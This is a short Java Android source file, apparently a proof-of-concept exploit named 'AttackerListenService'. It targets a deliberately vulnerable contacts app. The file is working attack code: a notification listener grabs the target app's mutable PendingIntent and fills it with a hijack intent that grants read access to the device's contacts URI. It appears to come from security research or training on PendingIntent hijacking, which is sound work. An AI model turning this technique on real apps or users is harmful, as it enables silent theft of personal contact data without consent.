package com.sambal0x.vulncontacts_poc;

import android.app.PendingIntent;
import android.content.ClipData;
import android.content.Intent;
import android.net.Uri;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import android.util.Log;

public class AttackerListenService extends NotificationListenerService {

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        // Only target the vulnerable app
        if (!sbn.getPackageName().equals("com.sambal0x.vulncontacts")) return;

        PendingIntent pi = sbn.getNotification().contentIntent;
        if (pi == null) return;

        // Our hijack intent
        Intent hijackIntent = new Intent();
        hijackIntent.setPackage("com.sambal0x.vulncontacts_poc");
        hijackIntent.setAction("MY.ACTION");
        hijackIntent.setClipData(
                ClipData.newRawUri(null, Uri.parse("content://contacts/people"))
        );
        hijackIntent.setFlags(
                Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_GRANT_READ_URI_PERMISSION
        );

        try {
            pi.send(getApplicationContext(), 0, hijackIntent, null, null);
        } catch (PendingIntent.CanceledException e) {
            e.printStackTrace();
        }
    }
}
